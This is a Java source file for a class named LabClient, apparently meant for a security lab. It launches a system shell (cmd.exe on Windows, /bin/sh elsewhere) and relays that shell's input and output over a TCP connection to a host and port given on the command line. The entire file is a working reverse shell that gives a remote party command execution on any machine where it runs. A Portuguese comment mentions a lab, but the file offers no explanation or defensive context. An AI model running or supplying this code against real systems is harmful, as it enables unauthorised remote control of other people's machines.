package org.example;

import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.Socket;

public class LabClient {
    public static void main(String[] args) throws Exception {
        String host = args[0];
        int port = Integer.parseInt(args[1]);
        boolean isWindows = System.getProperty("os.name").toLowerCase().contains("win");

        ProcessBuilder pb = isWindows
                ? new ProcessBuilder("cmd.exe")
                : new ProcessBuilder("/bin/sh");
        pb.redirectErrorStream(true);

        Process process = pb.start();
        try (Socket socket = new Socket(host, port)) {
            InputStream sockIn = socket.getInputStream();
            OutputStream sockOut = socket.getOutputStream();
            InputStream procIn = process.getInputStream();
            OutputStream procOut = process.getOutputStream();

            Thread toProcess = new Thread(() -> pipe(sockIn, procOut));
            Thread fromProcess = new Thread(() -> pipe(procIn, sockOut));
            toProcess.setDaemon(true);
            fromProcess.setDaemon(true);

            toProcess.start();
            fromProcess.start();
            process.waitFor();
        } finally {
            process.destroyForcibly();
        }
    }

    private static void pipe(InputStream in, OutputStream out) {
        byte[] buffer = new byte[4096];
        int read;
        try {
            while ((read = in.read(buffer)) != -1) {
                out.write(buffer, 0, read);
                out.flush();
            }
        } catch (IOException ignored) {
            // Encerra silenciosamente ao fechar socket/processo no lab
        }
    }
}